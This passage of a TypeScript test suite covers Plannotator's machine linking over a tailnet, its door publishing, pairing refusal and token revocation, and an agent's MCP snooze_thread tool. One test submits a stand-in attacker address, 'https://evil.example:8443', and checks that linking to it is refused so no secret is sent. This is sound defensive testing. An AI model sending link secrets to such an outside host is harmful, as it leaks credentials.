        return rows.some((r) => r.machine === OTHER) ? rows : null;
      });
      // The peer's own row is merged; none of its rows with this Inbox's ids is, and this Inbox's project stays its own.
      for (const id of own) expect(merged.filter((r) => r.thread_id === id).every((r) => r.machine !== OTHER)).toBe(true);
      const { serverSession } = (await (await fetch(`${base}/api/inbox/health`)).json()) as Json;
      for (const id of own) {
        for (const [method, route, body] of [
          ["GET", `threads/${id}`, null],
          ["POST", `messages/${id}/reply`, { words: "x", seen_through_seq: 1, idempotency_key: `k-${id}` }],
          ["POST", `messages/${id}/picks`, { picks: [], idempotency_key: `p-${id}` }],
          ["POST", `messages/${id}/send-now`, { idempotency_key: `s-${id}` }],
          ["POST", `threads/${id}/read`, { idempotency_key: `r-${id}` }],
          ["POST", `messages/${id}/resolve`, { resolved: true, idempotency_key: `a-${id}` }],
        ] as const) {
          const answer = await fetch(`${base}/api/inbox/m/${OTHER}/${route}`, {
            method,
            headers: { "Content-Type": "application/json", Origin: base },
            ...(body ? { body: JSON.stringify({ serverSession, ...body }) } : {}),
          });
          expect(answer.status).toBe(409);
          expect(((await answer.json()) as Json).code).toBe("id_is_local");
        }
      }
      // A write naming a local message in its body (an annotation) is refused the same way.
      const annotation = await fetch(`${base}/api/inbox/m/${OTHER}/annotations`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Origin: base },
        body: JSON.stringify({ serverSession, message_id: active, idempotency_key: "n-1" }),
      });
      expect(annotation.status).toBe(409);
      // And a new message into this Inbox's project, and a project route.
      const message = await fetch(`${base}/api/inbox/m/${OTHER}/messages`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Origin: base },
        body: JSON.stringify({ serverSession, project_id: project.id, body: "x", idempotency_key: "m-1" }),
      });
      expect(message.status).toBe(409);
      expect(((await message.json()) as Json).id).toBe(project.id);
      const projectRead = await fetch(`${base}/api/inbox/m/${OTHER}/projects/${project.id}/read`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Origin: base },
        body: JSON.stringify({ serverSession, batch_id: "b1", idempotency_key: "pr-1" }),
      });
      expect(projectRead.status).toBe(409);
      expect(reached).toEqual([]);
      expect(existsSync(join(dataDir, "inbox", "outbox", `${OTHER}.jsonl`))).toBe(false);
    } finally {
      inbox.stop();
      peer.stop(true);
    }
  }, 60_000);

  test("with Phones on, a machine never pairs (by code or secret) or connects over the Wi-Fi listener: the tailnet only", async () => {
    const devices = createInboxDevices({
      dataDir: scratch("plannotator-machines-wifi-"),
      serverSession: "0".repeat(32),
      port: () => 1,
      registry: () => ({ v: 1, pid: process.pid, port: 1, url: "", version: "dev", token: "t".repeat(64), serverSession: "0".repeat(32), startedAt: "" }),
      readBody: async (req) => (await req.json()) as Record<string, unknown>,
      dispatch: async () => Response.json({ ok: true }),
      phones: true,
    });
    const offer = devices.machineDoor.openMachineOffer();
    const pairUrl = new URL("http://127.0.0.1/api/inbox/device/pair");
    const pair = (body: Json, via: "wifi" | "tailnet") => devices.door(new Request(pairUrl, { method: "POST", body: JSON.stringify({ name: "Mini", platform: "machine", ...body }) }), pairUrl, via);
    for (const body of [{ code: offer.code }, { secret: offer.secret }]) {
      const refused = (await pair(body, "wifi"))!;
      expect(refused.status).toBe(403);
      expect(((await refused.json()) as Json).code).toBe("machine_not_accepted_here");
    }
    const paired = (await pair({ secret: offer.secret }, "tailnet"))!;
    expect(paired.status).toBe(201);
    const { token } = (await paired.json()) as Json;
    const healthUrl = new URL("http://127.0.0.1/api/inbox/device/health");
    const asked = (via: "wifi" | "tailnet") => devices.door(new Request(healthUrl, { headers: { Authorization: `Bearer ${token}` } }), healthUrl, via);
    expect((await asked("wifi"))!.status).toBe(403);
    expect((await asked("tailnet"))!.status).toBe(200);
  });

  test("link <code> publishes this side's door itself, and takes it down again when the link fails", async () => {
    const dataDir = scratch("plannotator-machines-link-door-");
    const tailscale = scriptedTailscale();
    const inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: tailscale.run });
    try {
      const base = `http://127.0.0.1:${inbox.port}`;
      const { serverSession } = (await (await fetch(`${base}/api/inbox/health`)).json()) as Json;
      const code = `plannotator://link?v=1&id=${OTHER}&name=Mini&secret=s3cr3t&code=123456`;
      const linked = await fetch(`${base}/api/inbox/machines/link`, { method: "POST", body: JSON.stringify({ serverSession, link: code, address: `http://127.0.0.1:${closedPort()}` }) });
      expect(((await linked.json()) as Json).code).toBe("machine_unreachable");
      expect(linked.status).toBe(502);
      // Published for the way back before the other machine was asked, then down again: nothing came of it.
      expect(tailscale.doorCalls()).toEqual(["on", "off"]);
      expect(inboxJson(dataDir).tailnet).toBeUndefined();
      // An address off the tailnet is never asked at all: no secret leaves for it.
      const elsewhere = await fetch(`${base}/api/inbox/machines/link`, { method: "POST", body: JSON.stringify({ serverSession, link: code, address: "https://evil.example:8443" }) });
      expect(elsewhere.status).toBe(422);
      expect(tailscale.doorCalls()).toEqual(["on", "off"]);
    } finally {
      inbox.stop();
    }
  }, 60_000);

  // ── Unlink with the other machine away, Phones off, its last link (two-mac-test-2, Bug A) ──

  const sessionOf = async (port: number) => ((await (await fetch(`http://127.0.0.1:${port}/api/inbox/health`)).json()) as Json).serverSession as string;
  const postTo = async (port: number, path: string, body: Json) =>
    fetch(`http://127.0.0.1:${port}${path}`, { method: "POST", body: JSON.stringify({ serverSession: await sessionOf(port), ...body }) });
  const linksIn = (dataDir: string) => (JSON.parse(readFileSync(join(dataDir, "inbox", "machines.json"), "utf8")) as Json).links as Json[];
  /** A device as the door keeps it now: the last line for its id in devices.jsonl. */
  const deviceIn = (dataDir: string, id: string) =>
    readFileSync(join(dataDir, "inbox", "devices.jsonl"), "utf8")
      .split("\n")
      .filter(Boolean)
      .map((line) => JSON.parse(line) as Json)
      .filter((line) => line.id === id)
      .at(-1)!.record as Json;

  /** A (its door published on 8443) and B, linked both ways with Phones off: B through A's door listener, as a tailnet peer would. */
  const linkedPair = async (prefix: string, aOptions: { unlinkedRefusalKeptMs?: number } = {}) => {
    const tsA = scriptedTailscale();
    const dataA = scratch(`plannotator-machines-${prefix}-a-`);
    const dataB = scratch(`plannotator-machines-${prefix}-b-`);
    const startA = (extra: { now?: () => Date } = {}) => startInboxServer({ dataDir: dataA, binaryPath: null, phones: false, tailscale: tsA.run, ...aOptions, ...extra });
    const startB = () => startInboxServer({ dataDir: dataB, binaryPath: null, phones: false, tailscale: scriptedTailscale().run });
    const a = await startA();
    const b = await startB();
    const offered = (await (await postTo(a.port, "/api/inbox/machines/offer", { tailscale: true })).json()) as Json;
    const doorA = tsA.serve.get(8443)!;
    const linked = await postTo(b.port, "/api/inbox/machines/link", { link: offered.link, address: doorA, back: `http://127.0.0.1:${b.port}` });
    expect(linked.status).toBe(201);
    const bId = linksIn(dataA)[0]!.id as string;
    // Both lines settled (no first dial still in flight), so "asleep" below means no request of B's reaches A.
    const online = async (port: number) =>
      (((await (await fetch(`http://127.0.0.1:${port}/api/inbox/machines`)).json()) as Json).machines as Json[]).every((m) => m.self || m.state === "online");
    await waitFor("A and B online to each other", async () => (await online(a.port)) && (await online(b.port)), 10_000);
    return { tsA, dataA, dataB, a, b, startA, startB, doorA, bId, tokenBA: linksIn(dataB)[0]!.token as string, deviceOfB: linksIn(dataA)[0]!.device_id as string };
  };

  test("an Unlink that could not reach the other machine keeps this door up, through a restart, until that machine is refused; then it comes down. Meanwhile the door serves nothing new", async () => {
    const pair = await linkedPair("owed");
    let { a, b } = pair;
    try {
      // B is asleep. A unlinks it: its last link, and B cannot be told.
      b.stop();
      const unlinked = await postTo(a.port, `/api/inbox/machines/${pair.bId}/unlink`, {});
      expect(unlinked.status).toBe(200);
      expect(((await unlinked.json()) as Json).told).toBe(false);
      expect(linksIn(pair.dataA)).toHaveLength(0);
      // The door stays published (B's next contact needs it), the switch stays on, and what is owed is on disk.
      expect(pair.tsA.doorCalls()).toEqual(["on"]);
      expect(pair.tsA.serve.get(8443)).toBe(pair.doorA);
      expect(inboxJson(pair.dataA).tailnet).toMatchObject({ https_port: 8443 });
      const owed = deviceIn(pair.dataA, pair.deviceOfB);
      expect(owed.revoked_at).toBeString();
      expect(Date.parse(owed.refusal_owed_until) - Date.now()).toBeGreaterThan(UNLINKED_REFUSAL_KEPT_MS - 60_000);

      // Nothing new is served while it is kept: no token, pairing with no offer open and any non-door route are the unknown
      // route; a token it does not know is told so, as while a machine is linked. B's own token is revoked (checked below).
      expect((await fetch(`${pair.doorA}/api/inbox/device/health`)).status).toBe(404);
      expect((await fetch(`${pair.doorA}/api/inbox/device/threads`)).status).toBe(404);
      expect((await fetch(`${pair.doorA}/api/inbox/threads`, { headers: { Authorization: `Bearer ${pair.tokenBA}` } })).status).toBe(404);
      expect((await fetch(`${pair.doorA}/api/inbox/health`)).status).toBe(404);
      const pairing = await fetch(`${pair.doorA}/api/inbox/device/pair`, { method: "POST", body: JSON.stringify({ code: "123456", name: "Evil", platform: "machine" }) });
      expect(pairing.status).toBe(404);
      const stranger = await fetch(`${pair.doorA}/api/inbox/device/threads`, { headers: { Authorization: "Bearer tok_nobody_issued" } });
      expect(stranger.status).toBe(401);
      expect(((await stranger.json()) as Json).code).toBe("device_token_invalid");
      expect(pair.tsA.serve.get(8443)).toBe(pair.doorA);

      // A restarts in between: the stop takes the door down, and the start publishes it again for B alone.
      a.stop();
      expect(pair.tsA.serve.has(8443)).toBe(false);
      a = await pair.startA();
      expect(pair.tsA.doorCalls()).toEqual(["on", "off", "on"]);
      expect(pair.tsA.serve.get(8443)).toBe(pair.doorA);

      // B wakes: its next contact gets device_revoked, it removes its side, and A's door comes down after that answer.
      b = await pair.startB();
      await waitFor("B forgot A at its next contact", () => linksIn(pair.dataB).length === 0, 30_000);
      await waitFor("A's door to come down", () => !pair.tsA.serve.has(8443), 10_000);
      expect(pair.tsA.doorCalls()).toEqual(["on", "off", "on", "off"]);
      expect(inboxJson(pair.dataA).tailnet).toBeUndefined();
      expect(deviceIn(pair.dataA, pair.deviceOfB).refusal_owed_until).toBeUndefined();
      expect(await fetch(`${pair.doorA}/api/inbox/device/health`).then(() => "open", () => "closed")).toBe("closed");
      // Settled: the next start runs no tailscale at all.
      a.stop();
      const calls = pair.tsA.calls.length;
      a = await pair.startA();
      expect(pair.tsA.calls.length).toBe(calls);
    } finally {
      a.stop();
      b.stop();
    }
  }, 90_000);

  test("the door kept for an unlinked machine that never comes back comes down at the time limit, running or across a restart", async () => {
    // Running: the limit passes while A is up (a short one here; a week by default).
    const quick = await linkedPair("limit", { unlinkedRefusalKeptMs: 1_500 });
    try {
      quick.b.stop();
      expect(((await (await postTo(quick.a.port, `/api/inbox/machines/${quick.bId}/unlink`, {})).json()) as Json).told).toBe(false);
      expect(quick.tsA.serve.get(8443)).toBe(quick.doorA);
      await waitFor("A's door to come down at the limit", () => !quick.tsA.serve.has(8443), 10_000);
      expect(quick.tsA.doorCalls()).toEqual(["on", "off"]);
      expect(inboxJson(quick.dataA).tailnet).toBeUndefined();
    } finally {
      quick.a.stop();
      quick.b.stop();
    }

    // Stopped: A is down when the limit passes, with the switch still on and the refusal still recorded.
    const away = await linkedPair("limit-restart");
    let a = away.a;
    try {
      away.b.stop();
      expect(((await (await postTo(a.port, `/api/inbox/machines/${away.bId}/unlink`, {})).json()) as Json).told).toBe(false);
      a.stop();
      expect(inboxJson(away.dataA).tailnet).toMatchObject({ https_port: 8443 });
      const calls = away.tsA.calls.length;
      // Started past the limit: nothing is owed any more, nothing is linked, so tailscale never runs.
      a = await away.startA({ now: () => new Date(Date.now() + UNLINKED_REFUSAL_KEPT_MS + 60_000) });
      expect(away.tsA.calls.length).toBe(calls);
      expect(away.tsA.serve.has(8443)).toBe(false);
      a.stop();
      // Within the limit it would have been published: the limit is what decided.
      a = await away.startA();
      expect(away.tsA.serve.get(8443)).toMatch(/^http:\/\/127\.0\.0\.1:\d+$/);
    } finally {
      a.stop();
      away.b.stop();
    }
  }, 90_000);

  test("a door a crash left published for an unlinked machine comes down at the first start past the limit, and only that runs", async () => {
    const pair = await linkedPair("crash");
    let a = pair.a;
    try {
      pair.b.stop();
      expect(((await (await postTo(a.port, `/api/inbox/machines/${pair.bId}/unlink`, {})).json()) as Json).told).toBe(false);
      // A is killed (kill -9, a dead battery) while the door is kept: no clean stop, so the mapping and its record stay.
      const left = readTailnetDoorRecord(pair.dataA)!;
      expect(left).toMatchObject({ https_port: 8443, target: pair.doorA, published: true });
      a.stop();
      writeTailnetDoorRecord(pair.dataA, left);
      pair.tsA.serve.set(8443, pair.doorA);
      const calls = pair.tsA.calls.length;
      // Started past the limit: nothing is linked or owed, so only the take-down of that leftover runs.
      a = await pair.startA({ now: () => new Date(Date.now() + UNLINKED_REFUSAL_KEPT_MS + 60_000) });
      expect(pair.tsA.calls.slice(calls)).toEqual([
        ["serve", "status", "--json"],
        ["serve", "--https=8443", "off"],
      ]);
      expect(pair.tsA.serve.has(8443)).toBe(false);
      expect(inboxJson(pair.dataA).tailnet).toBeUndefined();
      expect(readTailnetDoorRecord(pair.dataA)).toBeNull();
      expect(deviceIn(pair.dataA, pair.deviceOfB).refusal_owed_until).toBeUndefined();
      // Settled: the next start runs no tailscale at all.
      a.stop();
      const settled = pair.tsA.calls.length;
      a = await pair.startA();
      expect(pair.tsA.calls.length).toBe(settled);
    } finally {
      a.stop();
      pair.b.stop();
    }
  }, 90_000);

  test("a held port with nothing linked says how it is let go of (there is no machine to unlink), and it is: the next code takes a free port", async () => {
    // An older build's door in inbox.json, its port now someone else's, and nothing linked (two-mac-test-2, Nit B).
    const dataDir = scratch("plannotator-machines-held-unlinked-");
    (await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run })).stop();
    writeFileSync(join(dataDir, "inbox", "inbox.json"), JSON.stringify({ ...inboxJson(dataDir), version: "0.28.40", tailnet: { https_port: 8443, door_port: closedPort() } }));
    const tailscale = scriptedTailscale();
    const theirs = "http://127.0.0.1:62440";
    tailscale.serve.set(8443, theirs);
    const inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: tailscale.run });
    try {
      expect(tailscale.calls).toEqual([]);
      const code = `plannotator://link?v=1&id=${OTHER}&name=Mini&secret=s3cr3t&code=123456`;
      // Linking from here needs a way back; the kept port is held, so the link is refused, in words that fit nothing linked.
      const linked = await postTo(inbox.port, "/api/inbox/machines/link", { link: code, address: `http://127.0.0.1:${closedPort()}` });
      expect(linked.status).toBe(409);
      const refused = (await linked.json()) as Json;
      expect(refused.code).toBe("no_way_back");
      expect(refused.error).toContain("port 8443");
      expect(refused.error).toContain("Nothing is linked here");
      expect(refused.error).not.toContain("unlink each machine");
      expect([...tailscale.serve]).toEqual([[8443, theirs]]);
      // No code is open and nothing is linked, so the port was let go of: the next code takes a free one, theirs untouched.
      expect(inboxJson(dataDir).tailnet).toBeUndefined();
      const offered = (await (await postTo(inbox.port, "/api/inbox/machines/offer", { tailscale: true })).json()) as Json;
      expect(offered.tailnet).toBe("laptop.tail0000.ts.net:8444");
      expect(tailscale.serve.get(8443)).toBe(theirs);
    } finally {
      inbox.stop();
    }
  }, 60_000);
});

describe("an agent's snooze_thread of a linked machine's thread", () => {
  const dirs: string[] = [];
  const sandboxWas = process.env.PLANNOTATOR_TEST_SANDBOX;
  beforeAll(() => {
    process.env.PLANNOTATOR_TEST_SANDBOX = "1";
  });
  afterAll(() => {
    if (sandboxWas === undefined) delete process.env.PLANNOTATOR_TEST_SANDBOX;
    else process.env.PLANNOTATOR_TEST_SANDBOX = sandboxWas;
    for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
  });
  const scratch = (prefix: string) => {
    const dir = realpathSync(mkdtempSync(join(tmpdir(), prefix)));
    dirs.push(dir);
    return dir;
  };
  const start = (dataDir: string) => startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run });
  const mcp = async (port: number) => {
    const client = new Client({ name: "inbox-machines-snooze", version: "1.0.0" });
    await client.connect(new StreamableHTTPClientTransport(new URL(`http://127.0.0.1:${port}/mcp`)));
    return client;
  };
  type Snoozed = { isError?: boolean; content: { text: string }[]; structuredContent?: Json };
  const call = async (client: Client, thread_id: string, until: string | null) => (await client.callTool({ name: "snooze_thread", arguments: { thread_id, until } })) as Snoozed;
  const inSoon = () => new Date(Date.now() + 86_400_000).toISOString();
  const list = async (port: number) => (await (await fetch(`http://127.0.0.1:${port}/api/inbox/threads?archived=exclude&snoozed=exclude&machines=1`)).json()) as Json;
  const snoozedIds = async (port: number) => ((await list(port)).snoozed as Json[]).map((row) => row.thread_id);
  const rowOn = async (port: number, id: string) => JSON.stringify(((await list(port)).sections as Json[]).flatMap((s) => s.threads)).includes(id);

  test("the agent on A snoozes B's thread: it lives on B, leaves A's list, and ends; B away, the call says it waits, and it applies when B is back", async () => {
    const dataA = scratch("plannotator-snooze-agent-a-");
    const dataB = scratch("plannotator-snooze-agent-b-");
    const a = await start(dataA);
    let b = await start(dataB);
    const clients: Client[] = [];
    try {
      const offered = (await (await fetch(`http://127.0.0.1:${b.port}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: `http://127.0.0.1:${b.port}`, back: `http://127.0.0.1:${a.port}` }) });
      expect(linked.status).toBe(201);
      const onB = await mcp(b.port);
      const onA = await mcp(a.port);
      clients.push(onA, onB);
      const project = scratch("plannotator-snooze-agent-project-");
      const sent = (await onB.callTool({ name: "send_message", arguments: { project_path: project, agent_session: "ses_b", body: "Plain news" } })) as { structuredContent: { thread_id: string } };
      const thread = sent.structuredContent.thread_id;
      await waitFor("B's thread on A", () => rowOn(a.port, thread));

      const snoozed = await call(onA, thread, inSoon());
      expect(snoozed.isError).toBeUndefined();
      expect(snoozed.structuredContent!.snoozed.until).toEqual(expect.any(String));
      expect(snoozed.content[0]!.text).toContain("is snoozed until");
      // On B's store, not on A's, and out of A's sections.
      expect(b.store.snoozes().map((s) => s.thread_id)).toEqual([thread]);
      expect(a.store.snoozes()).toEqual([]);
      await waitFor("the band on A", async () => (await snoozedIds(a.port)).includes(thread));
      expect(await rowOn(a.port, thread)).toBe(false);

      const ended = await call(onA, thread, null);
      expect(ended.content[0]!.text).toMatch(new RegExp(`^Thread ${thread} on .+: snooze ended\\.$`));
      expect(ended.structuredContent).toMatchObject({ snoozed: null, ended: ended.content[0]!.text });
      expect(b.store.snoozes()).toEqual([]);
      await waitFor("back in A's sections", () => rowOn(a.port, thread));
      await waitFor("the band on A is empty", async () => !(await snoozedIds(a.port)).includes(thread));
      // Nothing left to take off: not "ended".
      const none = await call(onA, thread, null);
      expect(none.content[0]!.text).toMatch(new RegExp(`^Thread ${thread} on .+ is not snoozed\\.$`));
      expect(none.structuredContent!.ended).toBeUndefined();

      // B asleep: the words the window uses, nothing lost, and it lands when B is back.
      await onB.close();
      clients.pop();
      b.stop();
      await waitFor("B offline on A", async () => ((await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines`)).json()) as Json).machines.some((m: Json) => !m.self && m.state === "offline"), 30_000);
      // A time no snooze can take is refused now, with nothing held: never "this applies when it is back".
      const bad = await call(onA, thread, new Date(Date.now() - 60_000).toISOString());
      expect(bad.content[0]!.text).toStartWith("snooze_past: ");
      expect(await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/outbox`)).json()).toMatchObject({ waiting: [], notices: [] });
      const held = await call(onA, thread, inSoon());
      expect(held.isError).toBeUndefined();
      // Said in the structured result too: an MCP client may show the agent only that.
      expect(held.structuredContent!.held).toBe(held.content[0]!.text);
      expect(held.content[0]!.text).toMatch(/^Waiting for .+: this applies when .+ is back\.$/);
      b = await start(dataB);
      await waitFor("the held snooze on B", () => b.store.snoozes().some((s) => s.thread_id === thread), 45_000);
    } finally {
      for (const client of clients) await client.close().catch(() => {});
      a.stop();
      b.stop();
    }
  }, 120_000);

  /** A linked Inbox from before Snooze: its list says nothing of snoozes, its door has no such route. With `snoozes`, one that keeps them and answers `snooze`. */
  const olderDoor = (id: string, thread: string, seen: string[], snoozes = false, options: { row?: Json; snooze?: () => Response; door?: () => Response | null; streams?: ReadableStreamDefaultController[] } = {}) =>
    Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      idleTimeout: 0,
      fetch(req) {
        const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
        seen.push(`${req.method} ${route}`);
        const refused = options.door?.();
        if (refused) return refused;
        if (route === "health") return Response.json({ ok: true, inbox_id: id, machine_links: 1, version: "0.28.45" });
        if (route === "events") return new Response(new ReadableStream({ start: (c) => { options.streams?.push(c); c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)); } }), { headers: { "Content-Type": "text/event-stream" } });
        if (route === "threads") return Response.json({ cursor: 0, sections: [{ id: "new", threads: [{ thread_id: thread, project: { id: "prj_x" }, resolved_at: null, ...options.row }] }], projects: [], ...(snoozes ? { snoozes: true } : {}) });
        if (options.snooze && route.endsWith("/snooze")) return options.snooze();
        return Response.json({ code: "device_route_not_found", error: "Not a phone route." }, { status: 404 });
      },
    });
  const linkTo = (dataDir: string, peers: { id: string; port: number }[]) => {
    mkdirSync(join(dataDir, "inbox"), { recursive: true });
    const links = peers.map(({ id, port }, i) => ({ id, name: `Mini ${i + 1}`, token: `tok_${i}`, transport: { kind: "tailnet", url: `http://127.0.0.1:${port}` }, device_id: null, linked_at: "2026-10-30T00:00:00Z" }));
    writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000009" }, links }), { mode: 0o600 });
  };

  test("an older peer: refused in plain words before anything is sent, no notice left, and the viewer keeps working", async () => {
    const OLD = "ibx_01K00000000000000000000001";
    const thread = "msg_01K00000000000000000000001";
    const seen: string[] = [];
    const door = olderDoor(OLD, thread, seen);
    const dataDir = scratch("plannotator-snooze-agent-older-");
    linkTo(dataDir, [{ id: OLD, port: door.port as number }]);
    const inbox = await start(dataDir);
    const client = await mcp(inbox.port);
    try {
      const view = async () => ((await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/machines`)).json()) as Json).machines.find((m: Json) => m.id === OLD);
      await waitFor("the older machine's list", async () => (await view()).list_cursor !== null);
      expect((await view()).snoozes).toBe(false);
      const refused = await call(client, thread, inSoon());
      expect(refused.isError).toBe(true);
      expect(refused.content[0]!.text).toBe("machine_needs_update: Update Plannotator on Mini 1: it cannot snooze threads yet. Nothing changed.");
      expect(seen.some((line) => line.includes("snooze"))).toBe(false);
      const outbox = (await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/outbox`)).json()) as Json;
      expect(outbox).toMatchObject({ waiting: [], notices: [] });
      expect((await view()).state).toBe("online");
    } finally {
      await client.close().catch(() => {});
      inbox.stop();
      door.stop(true);
    }
  });

  /** A viewer linked to one stand-in door whose list has been read. */
  const withDoor = async (prefix: string, thread: string, snoozes: boolean, options: Parameters<typeof olderDoor>[4], run: (inbox: { port: number }, client: Client, seen: string[]) => Promise<void>) => {
    const id = "ibx_01K00000000000000000000004";
    const seen: string[] = [];
    const door = olderDoor(id, thread, seen, snoozes, options);
    const dataDir = scratch(prefix);
    linkTo(dataDir, [{ id, port: door.port as number }]);
    const inbox = await start(dataDir);
    const client = await mcp(inbox.port);
    try {
      await waitFor("that machine's list", async () => ((await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/machines`)).json()) as Json).machines.some((m: Json) => m.id === id && m.list_cursor !== null));
      await run(inbox, client, seen);
    } finally {
      await client.close().catch(() => {});
      inbox.stop();
      door.stop(true);
    }
  };
  const outboxOf = async (port: number) => (await (await fetch(`http://127.0.0.1:${port}/api/inbox/outbox`)).json()) as Json;

  test("an agent's mistake never leaves the machine or the person a word: a bad, past or too-far time and an archived row are refused here", async () => {
    await withDoor("plannotator-snooze-agent-mistake-", "msg_01K00000000000000000000005", true, { row: { resolved_at: "2026-11-01T00:00:00Z" } }, async (inbox, client, seen) => {
      const thread = "msg_01K00000000000000000000005";
      const year = new Date().getUTCFullYear();
      expect((await call(client, thread, new Date(Date.now() - 60_000).toISOString())).content[0]!.text).toStartWith("snooze_past: ");
      expect((await call(client, thread, `${year + 5}-01-01T00:00:00Z`)).content[0]!.text).toStartWith("validation_error: until: a time within");
      expect((await call(client, thread, "Nov 12")).content[0]!.text).toStartWith("validation_error: until: an ISO 8601 time");
      expect((await call(client, thread, inSoon())).content[0]!.text).toStartWith("thread_resolved: ");
      expect(seen.some((line) => line.endsWith("/snooze"))).toBe(false);
      expect(await outboxOf(inbox.port)).toMatchObject({ waiting: [], notices: [] });
    });
  });

  test("a machine's own refusal comes back as its code, and only a snooze that went through marks the person as having used Snooze", async () => {
    const was = process.env.PLANNOTATOR_DATA_DIR;
    const configDir = scratch("plannotator-snooze-agent-config-");
    process.env.PLANNOTATOR_DATA_DIR = configDir;
    const mark = () => savedConfig(configDir).inboxSnoozeIntro?.snoozedAt;
    try {
      let answer = () => Response.json({ error: "A newer Plannotator wrote these.", code: "snoozes_newer" }, { status: 409 });
      await withDoor("plannotator-snooze-agent-refused-", "msg_01K00000000000000000000006", true, { snooze: () => answer() }, async (_inbox, client) => {
        const thread = "msg_01K00000000000000000000006";
        const refused = await call(client, thread, inSoon());
        expect(refused.isError).toBe(true);
        expect(refused.content[0]!.text).toBe("snoozes_newer: A newer Plannotator wrote these.");
        expect(mark()).toBeUndefined();
        answer = () => Response.json({ snoozed: null });
        expect((await call(client, thread, null)).structuredContent!.snoozed).toBeNull();
        expect(mark()).toBeUndefined();
        const at = new Date().toISOString();
        answer = () => Response.json({ snoozed: { until: inSoon(), at } });
        expect((await call(client, thread, inSoon())).structuredContent!.snoozed.at).toBe(at);
        expect(mark()).toEqual(expect.any(String));
      });
    } finally {
      if (was === undefined) delete process.env.PLANNOTATOR_DATA_DIR;
      else process.env.PLANNOTATOR_DATA_DIR = was;
    }
  });

  test("the link is removed as the snooze arrives: the agent hears it was not delivered, not that it is waiting", async () => {
    await withDoor("plannotator-snooze-agent-revoked-", "msg_01K00000000000000000000007", true, { snooze: () => Response.json({ code: "device_revoked", error: "Link removed." }, { status: 401 }) }, async (_inbox, client) => {
      const refused = await call(client, "msg_01K00000000000000000000007", inSoon());
      expect(refused.isError).toBe(true);
      expect(refused.content[0]!.text).toStartWith("not_delivered: ");
    });
  });

  test("a link the other machine removed is no success: the thread is simply gone from here, and nothing waits for it", async () => {
    let gone = false;
    const revoked = () => Response.json({ code: "device_revoked", error: "Link removed." }, { status: 401 });
    const streams: ReadableStreamDefaultController[] = [];
    await withDoor("plannotator-snooze-agent-link-gone-", "msg_01K0000000000000000000000E", true, { door: () => (gone ? revoked() : null), streams }, async (inbox, client) => {
      gone = true;
      for (const stream of streams) stream.close();
      await waitFor("the link is gone", async () => ((await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/machines`)).json()) as Json).machines.every((m: Json) => m.id !== "ibx_01K00000000000000000000004"), 30_000);
      const refused = await call(client, "msg_01K0000000000000000000000E", inSoon());
      expect(refused.content[0]!.text).toBe("thread_not_found: No thread msg_01K0000000000000000000000E.");
      expect((await outboxOf(inbox.port)).waiting).toEqual([]);
    });
  }, 45_000);

  test("what the listed row says decides: a thread that came back from its archive snoozes, and ending a snooze is never refused as archived", async () => {
    const seen: string[] = [];
    await withDoor("plannotator-snooze-agent-came-back-", "msg_01K00000000000000000000008", true, { row: { resolved_at: "2026-11-01T00:00:00Z", back_from_archive: true }, snooze: () => { seen.push("snooze"); return Response.json({ snoozed: { until: inSoon(), at: new Date().toISOString() } }); } }, async (_inbox, client) => {
      expect((await call(client, "msg_01K00000000000000000000008", inSoon())).isError).toBeUndefined();
    });
    expect(seen).toEqual(["snooze"]);
    await withDoor("plannotator-snooze-agent-archived-end-", "msg_01K00000000000000000000009", true, { row: { resolved_at: "2026-11-01T00:00:00Z" }, snooze: () => { seen.push("end"); return Response.json({ snoozed: null }); } }, async (_inbox, client) => {
      expect((await call(client, "msg_01K00000000000000000000009", null)).isError).toBeUndefined();
    });
    expect(seen).toEqual(["snooze", "end"]);
  });

  test("only an explicit null says ended: a time that did not apply on a machine whose clock is ahead stays not snoozed, though a snooze was running", async () => {
    const thread = "msg_01K0000000000000000000000F";
    const running = { until: new Date(Date.now() + 30 * 86_400_000).toISOString(), at: new Date().toISOString() };
    await withDoor("plannotator-snooze-agent-clock-ahead-", thread, true, { row: { snoozed: running }, snooze: () => Response.json({ snoozed: null }) }, async (_inbox, client) => {
      const missed = await call(client, thread, inSoon());
      expect(missed.content[0]!.text).toMatch(new RegExp(`^Thread ${thread} on .+ is not snoozed\\.$`));
      expect(missed.structuredContent!.ended).toBeUndefined();
      const ended = await call(client, thread, null);
      expect(ended.content[0]!.text).toMatch(new RegExp(`^Thread ${thread} on .+: snooze ended\\.$`));
    });
  });

  test("a machine still answering past its wait is on its way: said as held, not as refused", async () => {
    let answered = () => {};
    const slow = new Promise<Response>((resolve) => { answered = () => resolve(Response.json({ snoozed: null })); });
    await withDoor("plannotator-snooze-agent-slow-", "msg_01K0000000000000000000000A", true, { snooze: () => slow as unknown as Response }, async (_inbox, client) => {
      const answer = await call(client, "msg_01K0000000000000000000000A", inSoon());
      answered();
      expect(answer.isError).toBeUndefined();
      expect(answer.structuredContent!.held).toBe(answer.content[0]!.text);
      expect(answer.content[0]!.text).toStartWith("Sending to ");
    });
  }, 20_000);

  test("an id that is no message id is not found, never maybe on a machine nothing is known of", async () => {
    const dataDir = scratch("plannotator-snooze-agent-garbage-");
    linkTo(dataDir, [{ id: "ibx_01K0000000000000000000000B", port: 9 }]);
    const inbox = await start(dataDir);
    const client = await mcp(inbox.port);
